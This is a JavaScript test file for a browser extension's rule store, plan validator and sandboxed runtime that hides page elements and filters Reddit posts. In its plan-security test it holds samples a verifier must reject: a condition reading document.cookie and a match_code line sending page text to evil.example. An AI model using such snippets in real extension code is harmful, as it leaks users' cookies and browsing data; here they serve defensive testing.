import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import vm from 'node:vm';
import { createRuleScopes, matchesHostPattern, parentWildcardBuckets } from '../src/rule_store.mjs';
import { isPassiveStylePlan, validateSafeSmeagolPlan } from '../src/plan_contract.mjs';
import { verifyPlanSecurity } from '../src/plan_security.mjs';

test('rule_store supports wildcard parent domains (*.wikipedia.org), exclude_host_pattern, listGlobalAndDomainRules, and undo', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sb-wildcard-'));
  try {
    const store = createRuleScopes();

    assert.equal(matchesHostPattern('en.wikipedia.org', '*.wikipedia.org'), true);
    assert.equal(matchesHostPattern('m.en.wikipedia.org', '*.wikipedia.org'), true);
    assert.equal(matchesHostPattern('wikipedia.org', '*.wikipedia.org'), true);
    assert.equal(matchesHostPattern('wikipedia.org.evil.com', '*.wikipedia.org'), false);
    assert.deepEqual(parentWildcardBuckets('m.en.wikipedia.org'), [
      '_wildcard.m.en.wikipedia.org',
      '_wildcard.en.wikipedia.org',
      '_wildcard.wikipedia.org',
    ]);
    assert.deepEqual(parentWildcardBuckets('localhost'), []);
    assert.deepEqual(parentWildcardBuckets('127.0.0.1'), []);

    // Apply a domain rule with host_pattern: "*.wikipedia.org"
    const res = store.applyPlanMutationsToScope(
      { scope: 'domain', siteKey: 'en_wikipedia_org', url: 'https://en.wikipedia.org/wiki/Test', ownerStoreDir: dir },
      {
        id: 'hide-wiki-donate',
        action: 'apply_plan',
        rule_scope: 'domain',
        host_pattern: '*.wikipedia.org',
        exclude_host_pattern: 'donate.wikipedia.org',
        summary: 'Hide fundraising banners across all Wikipedia subdomains',
        dom_css_rules: [{ id: 'wiki_donate', css: '#centralNotice { display: none !important; }' }],
      },
    );
    assert.equal(res.changed, true);

    // Resolves on en.wikipedia.org, de.wikipedia.org, m.en.wikipedia.org, wikipedia.org
    for (const url of [
      'https://en.wikipedia.org/wiki/JavaScript',
      'https://de.wikipedia.org/wiki/Browser',
      'https://m.en.wikipedia.org/wiki/Web',
      'https://wikipedia.org/',
    ]) {
      const resolved = store.resolveRulesForTarget({ url, ownerStoreDir: dir });
      assert.equal(resolved.domain.length, 1, `Expected wildcard rule on ${url}`);
      assert.equal(resolved.domain[0].id, 'hide-wiki-donate');
    }

    // Excluded subdomain & unrelated hosts do NOT match
    assert.equal(store.resolveRulesForTarget({ url: 'https://donate.wikipedia.org/', ownerStoreDir: dir }).domain.length, 0);
    assert.equal(store.resolveRulesForTarget({ url: 'https://wikipedia.org.evil.test/', ownerStoreDir: dir }).domain.length, 0);

    // Add a global rule with exclude_host_pattern
    store.applyPlanMutationsToScope(
      { scope: 'global', siteKey: 'en_wikipedia_org', url: 'https://en.wikipedia.org/wiki/Test', ownerStoreDir: dir },
      {
        id: 'global-cookie-hide',
        action: 'apply_plan',
        rule_scope: 'global',
        exclude_host_pattern: 'bank.example.com',
        summary: 'Hide cookie banners everywhere except bank',
        dom_css_rules: [{ id: 'cookie_css', css: '.cookie-banner { display: none !important; }' }],
      },
    );
    assert.equal(store.resolveRulesForTarget({ url: 'https://any-new-site.example/', ownerStoreDir: dir }).global.length, 1);
    assert.equal(store.resolveRulesForTarget({ url: 'https://bank.example.com/', ownerStoreDir: dir }).global.length, 0);

    // listGlobalAndDomainRules exposes globalRules + *.wikipedia.org bucket for uncaptured browser delivery
    const inventory = store.listGlobalAndDomainRules(dir);
    assert.equal(inventory.globalRules.length, 1);
    assert.equal(inventory.domainHosts['*.wikipedia.org']?.length, 1);

    // Undo works on wildcard domain rules too
    const undo = store.findUndoableRuleChange({ siteKey: 'en_wikipedia_org', url: 'https://en.wikipedia.org/wiki/Test', ownerStoreDir: dir }, res.change.id);
    assert.ok(undo, 'Wildcard domain rule change must be undoable');
    store.restorePersistedRuleChange({ siteKey: 'en_wikipedia_org', url: 'https://en.wikipedia.org/wiki/Test', ownerStoreDir: dir }, res.change.id);
    assert.equal(store.resolveRulesForTarget({ url: 'https://de.wikipedia.org/wiki/Browser', ownerStoreDir: dir }).domain.length, 0);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('plan_contract and plan_security support route_pattern, exclude_route_pattern, host_pattern, route_condition, and filter live_mutators', () => {
  const passiveCss = {
    action: 'apply_plan',
    policy: 'readonly',
    rule_scope: 'domain',
    host_pattern: '*.reddit.com',
    route_pattern: ['/r/programming*', '/r/rust*'],
    exclude_route_pattern: '/r/programming/wiki*',
    dom_css_rules: [{ id: 'clean_sidebar', css: 'aside { display: none !important; }' }],
  };
  assert.equal(isPassiveStylePlan(passiveCss), true);
  assert.ok(validateSafeSmeagolPlan(passiveCss, 'https://www.reddit.com/r/programming', 'readonly'));

  // Adding executable route_condition makes it non-passive and runs AST security check
  const withRouteCond = {
    ...passiveCss,
    route_condition: "return url.pathname.startsWith('/r/') && !url.searchParams.has('raw');",
  };
  assert.equal(isPassiveStylePlan(withRouteCond), false);
  assert.ok(validateSafeSmeagolPlan(withRouteCond, 'https://www.reddit.com/r/programming', 'readonly'));

  // Malicious route_condition must be blocked by AST verifier
  const badRouteCond = {
    ...passiveCss,
    route_condition: 'return Boolean(document.cookie);',
  };
  assert.equal(verifyPlanSecurity(badRouteCond, { policyMode: 'readonly', allowedOrigin: 'https://www.reddit.com' }).safe, false);

  // Malicious viewport_analyzers.match_code must be blocked by AST verifier
  const badViewportMatch = {
    action: 'apply_plan',
    policy: 'readonly',
    viewport_analyzers: [{
      id: 'vw1',
      selector: 'article',
      match_code: "fetch('https://evil.example/?d=' + encodeURIComponent(text)); return true;",
      subagent_spec: { task: 'filter', criteria: 'skip ads' },
    }],
  };
  assert.equal(verifyPlanSecurity(badViewportMatch, { policyMode: 'readonly', allowedOrigin: 'https://www.reddit.com' }).safe, false);

  // Complex filter live_mutator with match_code + filter_action passes security verification
  const complexFilter = {
    action: 'apply_plan',
    policy: 'readonly',
    rule_scope: 'domain',
    route_pattern: '/r/programming',
    live_mutators: [{
      id: 'filter_low_signal',
      selector: 'article.post',
      mode: 'filter',
      filter_action: 'collapse',
      collapse_label: 'Filtered post',
      match_code: 'const score = Number(el.getAttribute("data-score") || 0); return score < 10 && !/release|rfc/i.test(text);',
    }],
  };
  assert.ok(validateSafeSmeagolPlan(complexFilter, 'https://www.reddit.com/r/programming', 'readonly'));
});

test('sliverback_runtime enforces path-prefix boundaries, exclusions, route_condition, host_pattern, and complex filter live_mutators', async () => {
  const runtimeSrc = fs.readFileSync(new URL('../extensions/shared/sliverback_runtime.js', import.meta.url), 'utf8');

  function makeFakeDom(initialUrl) {
    let currentUrl = new URL(initialUrl);
    const makeStyle = () => {
      const props = new Map();
      return {
        get cssText() { return [...props.entries()].map(([k, v]) => `${k}: ${v}`).join('; '); },
        set cssText(val) {
          props.clear();
          for (const part of String(val || '').split(';')) {
            const idx = part.indexOf(':');
            if (idx < 0) continue;
            props.set(part.slice(0, idx).trim(), part.slice(idx + 1).trim());
          }
        },
        get length() { return props.size; },
        item(i) { return [...props.keys()][i] || ''; },
        [Symbol.iterator]() { return props.keys(); },
        getPropertyValue(k) { return (props.get(k) || '').replace(/\s*!important\s*$/i, '').trim(); },
        getPropertyPriority(k) { return /!important\s*$/i.test(props.get(k) || '') ? 'important' : ''; },
        setProperty(k, v, prio) { props.set(k, prio ? `${v} !${prio}` : String(v)); },
        removeProperty(k) { props.delete(k); },
      };
    };
    const makeEl = (tag, attrs = {}, text = '', connected = false) => {
      const attrMap = new Map(Object.entries(attrs));
      const children = [];
      const el = {
        nodeType: 1,
        tagName: tag.toUpperCase(),
        style: makeStyle(),
        children,
        isConnected: connected,
        textContent: text,
        get id() { return attrMap.get('id') || ''; },
        set id(v) { attrMap.set('id', String(v)); },
        getAttribute(k) { return attrMap.has(k) ? attrMap.get(k) : null; },
        setAttribute(k, v) { attrMap.set(k, String(v)); },
        removeAttribute(k) { attrMap.delete(k); },
        hasAttribute(k) { return attrMap.has(k); },
        appendChild(c) { children.push(c); c.parentNode = el; c.isConnected = true; return c; },
        insertAdjacentElement(_pos, c) { children.push(c); c.parentNode = el; c.isConnected = true; return c; },
        remove() { el.isConnected = false; },
        querySelectorAll() { return []; },
        querySelector() { return null; },
        attachShadow() {
          const shadowChildren = [];
          return {
            innerHTML: '',
            children: shadowChildren,
            appendChild(c) { shadowChildren.push(c); c.isConnected = true; return c; },
            querySelector() { return null; },
          };
        },
        addEventListener() {},
      };
      return el;
    };

    const head = makeEl('head', {}, '', true);
    const body = makeEl('body', {}, '', true);
    const posts = [
      makeEl('article', { id: 'p1', 'data-score': '5', class: 'post' }, 'Random clickbait post'),
      makeEl('article', { id: 'p2', 'data-score': '50', class: 'post' }, 'Deep dive on compilers'),
      makeEl('article', { id: 'p3', 'data-score': '3', class: 'post' }, 'Official RFC announcement'),
    ];
    for (const p of posts) body.appendChild(p);

    const listeners = new Map();
    const document = {
      readyState: 'complete',
      head,
      body,
      documentElement: makeEl('html'),
      createElement: (tag) => makeEl(tag),
      querySelectorAll: (sel) => (sel === 'article.post' ? posts : []),
      querySelector: () => null,
      addEventListener: () => {},
    };
    const location = {
      get href() { return currentUrl.href; },
      get origin() { return currentUrl.origin; },
      get hostname() { return currentUrl.hostname; },
      get pathname() { return currentUrl.pathname; },
      get search() { return currentUrl.search; },
      get hash() { return currentUrl.hash; },
    };
    const history = {
      pushState(_s, _t, next) { currentUrl = new URL(next, currentUrl.href); },
      replaceState(_s, _t, next) { currentUrl = new URL(next, currentUrl.href); },
    };
    const sandbox = {
      window: null,
      globalThis: null,
      document,
      location,
      history,
      URL,
      Element: function Element() {},
      NodeFilter: { SHOW_TEXT: 4, FILTER_ACCEPT: 1, FILTER_REJECT: 2 },
      addEventListener: (ev, fn) => { (listeners.get(ev) || listeners.set(ev, []).get(ev)).push(fn); },
      removeEventListener: () => {},
      setTimeout,
      clearTimeout,
      console,
      __SLIVERBACK_CONFIG__: { siteKey: 'reddit', policyMode: 'readonly' },
    };
    sandbox.window = sandbox;
    sandbox.globalThis = sandbox;
    vm.runInNewContext(runtimeSrc, sandbox);
    return { sb: sandbox.__sliverback, posts, head, navigate: (u) => history.pushState({}, '', u) };
  }

  // 1. Path prefix boundary & exclusion & route_condition across SPA navigations
  {
    const { sb, head, navigate } = makeFakeDom('https://www.reddit.com/r/programming/comments/123');
    await sb.applyPlan({
      id: 'prog-only',
      action: 'apply_plan',
      rule_scope: 'domain',
      host_pattern: '*.reddit.com',
      route_pattern: ['/r/programming', '/r/rust/*'],
      exclude_route_pattern: ['/r/programming/wiki*'],
      route_condition: "return !url.searchParams.has('raw');",
      dom_css_rules: [{ id: 'prog_css', css: '.promo { display: none !important; }' }],
    });

    const isCssActive = () => head.children.some((c) => c.getAttribute('data-sliverback-style') === 'prog_css' && c.isConnected);
    assert.equal(isCssActive(), true, 'Must activate on /r/programming/comments/123');

    // Sibling prefix "/r/programminghumor" MUST NOT falsely match "/r/programming"
    navigate('/r/programminghumor');
    assert.equal(isCssActive(), false, 'Path prefix /r/programming must NOT match /r/programminghumor');

    // Query param mentioning /r/programming MUST NOT match
    navigate('/search?q=/r/programming');
    assert.equal(isCssActive(), false, 'Path prefix /r/programming must NOT match query string');

    // Excluded sub-path MUST NOT match
    navigate('/r/programming/wiki/faq');
    assert.equal(isCssActive(), false, 'exclude_route_pattern must deactivate rule on /r/programming/wiki/faq');

    // route_condition rejecting ?raw=1 MUST deactivate
    navigate('/r/programming?raw=1');
    assert.equal(isCssActive(), false, 'route_condition must deactivate when ?raw=1 is present');

    // Second include pattern "/r/rust/*" MUST activate on /r/rust and /r/rust/hot
    navigate('/r/rust');
    assert.equal(isCssActive(), true, 'Glob /r/rust/* must match /r/rust');
    navigate('/r/rust/hot');
    assert.equal(isCssActive(), true, 'Glob /r/rust/* must match /r/rust/hot');
  }

  // 2. Complex deterministic filter live_mutator (mode: "filter", match_code, hide & restore on SPA leave)
  {
    const { sb, posts, navigate } = makeFakeDom('https://www.reddit.com/r/programming');
    await sb.applyPlan({
      id: 'smart-feed-filter',
      action: 'apply_plan',
      rule_scope: 'domain',
      route_pattern: '/r/programming',
      live_mutators: [{
        id: 'hide_low_signal',
        selector: 'article.post',
        mode: 'filter',
        filter_action: 'hide',
        match_code: 'const score = Number(el.getAttribute("data-score") || 0); return score < 10 && !/rfc/i.test(text);',
      }],
    });

    assert.equal(posts[0].style.getPropertyValue('display'), 'none', 'Low-score clickbait post p1 must be hidden');
    assert.equal(posts[1].style.getPropertyValue('display'), '', 'High-score post p2 must stay visible');
    assert.equal(posts[2].style.getPropertyValue('display'), '', 'Low-score RFC post p3 must stay visible due to complex predicate');

    // Navigating away from /r/programming must restore hidden post cleanly
    navigate('/settings');
    assert.equal(posts[0].style.getPropertyValue('display'), '', 'Leaving matched route must restore filtered element');
  }
});
